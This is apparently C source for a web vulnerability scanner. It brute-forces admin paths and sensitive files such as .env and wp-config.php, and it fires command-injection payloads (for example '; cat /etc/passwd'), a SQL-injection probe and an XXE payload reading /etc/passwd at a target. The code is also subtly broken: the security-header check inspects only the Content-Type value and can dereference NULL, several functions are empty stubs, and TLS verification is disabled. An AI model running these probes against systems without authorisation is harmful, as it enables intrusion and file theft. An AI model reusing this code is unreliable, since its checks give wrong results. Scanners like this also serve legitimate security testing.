#include "../../include/web/web_scanner.h"

const char *common_directories[] = {
    "admin", "administrator", "wp-admin", "phpmyadmin", "cpanel", "control",
    "panel", "manager", "management", "login", "signin", "auth", "access",
    "dashboard", "console", "backend", "private", "secure", "restricted",
    "config", "configuration", "settings", "setup", "install", "installation",
    "backup", "backups", "old", "archive", "archives", "temp", "tmp",
    "test", "testing", "dev", "development", "staging", "prod", "production",
    "api", "apis", "rest", "graphql", "soap", "webservice", "ws",
    "uploads", "upload", "files", "file", "documents", "docs", "images",
    "img", "pics", "pictures", "media", "assets", "static", "resources",
    "includes", "inc", "lib", "libs", "library", "libraries", "vendor",
    "modules", "mod", "plugins", "addons", "extensions", "components",
    "scripts", "js", "css", "styles", "fonts", "data", "database", "db",
    "logs", "log", "debug", "error", "errors", "status", "health",
    "info", "information", "about", "help", "support", "contact",
    "search", "browse", "explore", "view", "display", "show", "list",
    "home", "index", "main", "default", "root", "base", "www",
    NULL
};

const char *common_files[] = {
    "index.html", "index.php", "index.asp", "index.aspx", "index.jsp",
    "default.html", "default.php", "default.asp", "default.aspx",
    "home.html", "home.php", "main.html", "main.php", "welcome.html",
    "robots.txt", "sitemap.xml", "crossdomain.xml", "clientaccesspolicy.xml",
    "web.config", "htaccess", ".htaccess", "httpd.conf", "apache.conf",
    "config.php", "configuration.php", "settings.php", "database.php",
    "db.php", "connect.php", "connection.php", "mysql.php", "pgsql.php",
    "readme.txt", "README.md", "changelog.txt", "CHANGELOG.md",
    "license.txt", "LICENSE", "todo.txt", "TODO", "install.txt",
    "phpinfo.php", "info.php", "test.php", "debug.php", "error.php",
    "backup.sql", "database.sql", "dump.sql", "export.sql", "data.sql",
    "admin.php", "login.php", "signin.php", "auth.php", "panel.php",
    "wp-config.php", "config.inc.php", "settings.inc.php", "local.php",
    ".env", ".environment", "environment.php", "env.php", ".config",
    "server-status", "server-info", "status", "health", "ping",
    NULL
};

const char *admin_paths[] = {
    "/admin", "/administrator", "/admin.php", "/admin.html", "/admin/",
    "/wp-admin", "/wp-admin/", "/phpmyadmin", "/phpmyadmin/", "/pma",
    "/cpanel", "/cpanel/", "/control", "/control/", "/panel", "/panel/",
    "/manager", "/manager/", "/management", "/management/", "/console",
    "/login", "/login.php", "/login.html", "/signin", "/signin.php",
    "/auth", "/authenticate", "/access", "/restricted", "/private",
    "/dashboard", "/backend", "/secure", "/secret", "/hidden",
    NULL
};

const char *backup_extensions[] = {
    ".bak", ".backup", ".old", ".orig", ".tmp", ".temp", ".swp",
    ".save", ".copy", ".1", ".2", ".3", "~", ".backup~",
    NULL
};

extern const char *sql_injection_payloads[];

extern const char *xss_payloads[];

const char *command_injection_payloads[] = {
    "; ls", "; dir", "| ls", "| dir", "&& ls", "&& dir",
    "; whoami", "| whoami", "&& whoami", "; id", "| id", "&& id",
    "; cat /etc/passwd", "| cat /etc/passwd", "&& cat /etc/passwd",
    "; ping -c 1 127.0.0.1", "| ping -c 1 127.0.0.1", "&& ping -c 1 127.0.0.1",
    "`ls`", "$(ls)", "${ls}", "$(whoami)", "`whoami`", "${whoami}",
    NULL
};

extern const char *directory_traversal_payloads[];

static CURL *curl_handle = NULL;

int init_web_scanner(void) {
    if (curl_global_init(CURL_GLOBAL_DEFAULT) != CURLE_OK) {
        return -1;
    }

    curl_handle = curl_easy_init();
    if (!curl_handle) {
        curl_global_cleanup();
        return -1;
    }

    curl_easy_setopt(curl_handle, CURLOPT_USERAGENT,
        "Mozilla/5.0 (compatible; VulnScanner/2.1; +https://example.com)");
    curl_easy_setopt(curl_handle, CURLOPT_TIMEOUT, 30L);
    curl_easy_setopt(curl_handle, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(curl_handle, CURLOPT_MAXREDIRS, 5L);
    curl_easy_setopt(curl_handle, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(curl_handle, CURLOPT_SSL_VERIFYHOST, 0L);

    return 0;
}

void cleanup_web_scanner(void) {
    if (curl_handle) {
        curl_easy_cleanup(curl_handle);
    }
    curl_global_cleanup();
}

size_t write_callback(void *contents, size_t size, size_t nmemb, http_response_t *response) {
    size_t realsize = size * nmemb;
    char *ptr = realloc(response->data, response->size + realsize + 1);

    if (!ptr) return 0;

    response->data = ptr;
    memcpy(&(response->data[response->size]), contents, realsize);
    response->size += realsize;
    response->data[response->size] = 0;

    return realsize;
}

int make_http_request(const char *url, const char *method, const char *headers, const char *data, http_response_t *response) {
    if (!curl_handle) return -1;

    response->data = malloc(1);
    response->size = 0;

    curl_easy_setopt(curl_handle, CURLOPT_URL, url);
    curl_easy_setopt(curl_handle, CURLOPT_WRITEFUNCTION, write_callback);
    curl_easy_setopt(curl_handle, CURLOPT_WRITEDATA, response);

    if (method && strcmp(method, "POST") == 0) {
        curl_easy_setopt(curl_handle, CURLOPT_POST, 1L);
        if (data) {
            curl_easy_setopt(curl_handle, CURLOPT_POSTFIELDS, data);
        }
    } else if (method && strcmp(method, "HEAD") == 0) {
        curl_easy_setopt(curl_handle, CURLOPT_NOBODY, 1L);
    }

    if (headers) {
        struct curl_slist *header_list = NULL;
        header_list = curl_slist_append(header_list, headers);
        curl_easy_setopt(curl_handle, CURLOPT_HTTPHEADER, header_list);
    }

    CURLcode res = curl_easy_perform(curl_handle);

    return (res == CURLE_OK) ? 0 : -1;
}

int scan_web_application(const char *target, int port, web_scan_result_t *result) {
    memset(result, 0, sizeof(web_scan_result_t));
    strcpy(result->target, target);
    result->port = port;
    strcpy(result->scheme, (port == 443 || port == 8443) ? "https" : "http");
    result->is_https = (port == 443 || port == 8443);

    char base_url[512];
    snprintf(base_url, sizeof(base_url), "%s://%s:%d", result->scheme, target, port);

    http_response_t response = {0};
    if (make_http_request(base_url, "GET", NULL, NULL, &response) == 0) {
        long status_code;
        curl_easy_getinfo(curl_handle, CURLINFO_RESPONSE_CODE, &status_code);
        result->info.status_code = (int)status_code;

        double response_time;
        curl_easy_getinfo(curl_handle, CURLINFO_TOTAL_TIME, &response_time);
        result->info.response_time = (long)(response_time * 1000);

        if (response.data) {
            char *title_start = strstr(response.data, "<title>");
            if (title_start) {
                title_start += 7;
                char *title_end = strstr(title_start, "</title>");
                if (title_end) {
                    int len = title_end - title_start;
                    if (len < 255) {
                        strncpy(result->info.title, title_start, len);
                        result->info.title[len] = '\0';
                    }
                }
            }
            free(response.data);
        }
    }

    detect_cms_framework(base_url, &result->info);
    detect_waf(base_url, &result->info);
    analyze_security_headers(base_url, &result->security_headers_score);

    perform_directory_bruteforce(base_url, &result->directories, &result->dir_count);
    check_backup_files(base_url, NULL, NULL);
    check_exposed_files(base_url, NULL, NULL);
    analyze_forms(base_url, &result->forms, &result->form_count);

    result->vulnerabilities = malloc(100 * sizeof(web_vulnerability_t));
    result->vuln_count = 0;

    int temp_count = 0;
    web_vulnerability_t *temp_vulns = NULL;

    test_sql_injection(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    test_xss_vulnerabilities(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    test_command_injection(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    test_directory_traversal(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    test_xxe_vulnerability(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    test_csrf_protection(base_url, &temp_vulns, &temp_count);
    if (temp_vulns) {
        memcpy(&result->vulnerabilities[result->vuln_count], temp_vulns, temp_count * sizeof(web_vulnerability_t));
        result->vuln_count += temp_count;
        free(temp_vulns);
        temp_vulns = NULL;
        temp_count = 0;
    }

    return 0;
}

int perform_directory_bruteforce(const char *base_url, directory_entry_t **directories, int *count) {
    *directories = malloc(1000 * sizeof(directory_entry_t));
    *count = 0;

    for (int i = 0; common_directories[i] && *count < 1000; i++) {
        char url[1024];
        snprintf(url, sizeof(url), "%s/%s", base_url, common_directories[i]);

        http_response_t response = {0};
        if (make_http_request(url, "HEAD", NULL, NULL, &response) == 0) {
            long status_code;
            curl_easy_getinfo(curl_handle, CURLINFO_RESPONSE_CODE, &status_code);

            if (status_code == 200 || status_code == 301 || status_code == 302) {
                strcpy((*directories)[*count].directory, common_directories[i]);
                (*directories)[*count].status_code = (int)status_code;
                (*count)++;
            }
        }

        if (response.data) {
            free(response.data);
        }
    }

    return *count;
}

int detect_cms_framework(const char *url, web_info_t *info) {
    http_response_t response = {0};
    if (make_http_request(url, "GET", NULL, NULL, &response) != 0) {
        return -1;
    }

    if (response.data) {
        if (strstr(response.data, "wp-content") || strstr(response.data, "wordpress")) {
            strcpy(info->cms, "WordPress");
        } else if (strstr(response.data, "/sites/default/files") || strstr(response.data, "Drupal")) {
            strcpy(info->cms, "Drupal");
        } else if (strstr(response.data, "/modules/") || strstr(response.data, "Joomla")) {
            strcpy(info->cms, "Joomla");
        } else if (strstr(response.data, "Powered by Magento")) {
            strcpy(info->cms, "Magento");
        } else if (strstr(response.data, "Shopify")) {
            strcpy(info->cms, "Shopify");
        }

        if (strstr(response.data, "Laravel")) {
            strcpy(info->framework, "Laravel");
        } else if (strstr(response.data, "Django")) {
            strcpy(info->framework, "Django");
        } else if (strstr(response.data, "Rails")) {
            strcpy(info->framework, "Ruby on Rails");
        } else if (strstr(response.data, "Spring")) {
            strcpy(info->framework, "Spring Framework");
        } else if (strstr(response.data, "Express")) {
            strcpy(info->framework, "Express.js");
        } else if (strstr(response.data, "React")) {
            strcpy(info->framework, "React");
        } else if (strstr(response.data, "Angular")) {
            strcpy(info->framework, "Angular");
        } else if (strstr(response.data, "Vue")) {
            strcpy(info->framework, "Vue.js");
        }

        free(response.data);
    }

    return 0;
}

int detect_waf(const char *url, web_info_t *info) {
    char malicious_url[1024];
    snprintf(malicious_url, sizeof(malicious_url), "%s/?id=1' OR 1=1--", url);

    http_response_t response = {0};
    if (make_http_request(malicious_url, "GET", NULL, NULL, &response) == 0) {
        long status_code;
        curl_easy_getinfo(curl_handle, CURLINFO_RESPONSE_CODE, &status_code);

        if (status_code == 403 || status_code == 406 || status_code == 501) {
            info->has_waf = 1;

            if (response.data) {
                if (strstr(response.data, "CloudFlare") || strstr(response.data, "cloudflare")) {
                    strcpy(info->waf_type, "CloudFlare");
                } else if (strstr(response.data, "Incapsula")) {
                    strcpy(info->waf_type, "Incapsula");
                } else if (strstr(response.data, "ModSecurity")) {
                    strcpy(info->waf_type, "ModSecurity");
                } else if (strstr(response.data, "AWS WAF")) {
                    strcpy(info->waf_type, "AWS WAF");
                } else if (strstr(response.data, "Akamai")) {
                    strcpy(info->waf_type, "Akamai");
                } else {
                    strcpy(info->waf_type, "Unknown WAF");
                }
                free(response.data);
            }
        }
    }

    return info->has_waf;
}

int analyze_security_headers(const char *url, int *score) {
    *score = 0;

    http_response_t response = {0};
    if (make_http_request(url, "HEAD", NULL, NULL, &response) != 0) {
        return -1;
    }

    char *headers;
    curl_easy_getinfo(curl_handle, CURLINFO_CONTENT_TYPE, &headers);

    if (strstr(headers, "X-Frame-Options")) *score += 15;
    if (strstr(headers, "X-XSS-Protection")) *score += 10;
    if (strstr(headers, "X-Content-Type-Options")) *score += 10;
    if (strstr(headers, "Strict-Transport-Security")) *score += 20;
    if (strstr(headers, "Content-Security-Policy")) *score += 25;
    if (strstr(headers, "Referrer-Policy")) *score += 5;
    if (strstr(headers, "Feature-Policy")) *score += 5;
    if (strstr(headers, "Permissions-Policy")) *score += 10;

    if (response.data) {
        free(response.data);
    }

    return 0;
}


int test_xss_vulnerabilities(const char *url, web_vulnerability_t **vulns, int *count) {
    *vulns = malloc(50 * sizeof(web_vulnerability_t));
    *count = 0;

    for (int i = 0; xss_payloads[i] && *count < 50; i++) {
        char test_url[2048];
        snprintf(test_url, sizeof(test_url), "%s/?q=%s", url, xss_payloads[i]);

        http_response_t response = {0};
        if (make_http_request(test_url, "GET", NULL, NULL, &response) == 0) {
            if (response.data && strstr(response.data, xss_payloads[i])) {
                strcpy((*vulns)[*count].vulnerability, "Cross-Site Scripting (XSS)");
                strcpy((*vulns)[*count].description, "Reflected XSS vulnerability detected");
                strcpy((*vulns)[*count].payload, xss_payloads[i]);
                strncpy((*vulns)[*count].evidence, response.data, 2047);
                (*vulns)[*count].severity = SEVERITY_MEDIUM;
                strcpy((*vulns)[*count].cwe, "CWE-79");
                (*count)++;
            }

            if (response.data) {
                free(response.data);
            }
        }
    }

    return *count;
}


int test_directory_traversal(const char *url, web_vulnerability_t **vulns, int *count) {
    *vulns = malloc(30 * sizeof(web_vulnerability_t));
    *count = 0;

    for (int i = 0; directory_traversal_payloads[i] && *count < 30; i++) {
        char test_url[2048];
        snprintf(test_url, sizeof(test_url), "%s/?file=%s", url, directory_traversal_payloads[i]);

        http_response_t response = {0};
        if (make_http_request(test_url, "GET", NULL, NULL, &response) == 0) {
            if (response.data) {
                if (strstr(response.data, "root:x:0:0") ||
                    strstr(response.data, "[boot loader]") ||
                    strstr(response.data, "for 16-bit app support")) {

                    strcpy((*vulns)[*count].vulnerability, "Directory Traversal");
                    strcpy((*vulns)[*count].description, "Path traversal vulnerability detected");
                    strcpy((*vulns)[*count].payload, directory_traversal_payloads[i]);
                    strncpy((*vulns)[*count].evidence, response.data, 2047);
                    (*vulns)[*count].severity = SEVERITY_HIGH;
                    strcpy((*vulns)[*count].cwe, "CWE-22");
                    (*count)++;
                }
                free(response.data);
            }
        }
    }

    return *count;
}

int test_file_inclusion(const char *url, web_vulnerability_t **vulns, int *count) {
    (void)url; (void)vulns; (void)count; 
    return 0;
}

int test_xxe_vulnerability(const char *url, web_vulnerability_t **vulns, int *count) {
    *vulns = malloc(10 * sizeof(web_vulnerability_t));
    *count = 0;

    const char *xxe_payload =
        "<?xml version=\"1.0\"?>"
        "<!DOCTYPE foo ["
        "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"
        "]>"
        "<foo>&xxe;</foo>";

    http_response_t response = {0};
    if (make_http_request(url, "POST", "Content-Type: application/xml", xxe_payload, &response) == 0) {
        if (response.data && strstr(response.data, "root:x:0:0")) {
            strcpy((*vulns)[*count].vulnerability, "XML External Entity (XXE)");
            strcpy((*vulns)[*count].description, "XXE vulnerability allowing file disclosure");
            strcpy((*vulns)[*count].payload, xxe_payload);
            strncpy((*vulns)[*count].evidence, response.data, 2047);
            (*vulns)[*count].severity = SEVERITY_HIGH;
            strcpy((*vulns)[*count].cwe, "CWE-611");
            (*count)++;
        }

        if (response.data) {
            free(response.data);
        }
    }

    return *count;
}

int test_csrf_protection(const char *url, web_vulnerability_t **vulns, int *count) {
    (void)url; (void)vulns; (void)count; 
    return 0;
}

int test_clickjacking(const char *url, web_vulnerability_t **vulns, int *count) {
    (void)url; (void)vulns; (void)count; 
    return 0;
}

int analyze_forms(const char *url, char **forms, int *count) {
    (void)url; (void)forms; (void)count; 
    return 0;
}


int check_exposed_files(const char *base_url, directory_entry_t **files, int *count) {
    (void)base_url; (void)files; (void)count; 
    return 0;
}

int spider_website(const char *base_url, char ***urls, int *count) {
    (void)base_url; (void)urls; (void)count;
    return 0;
}

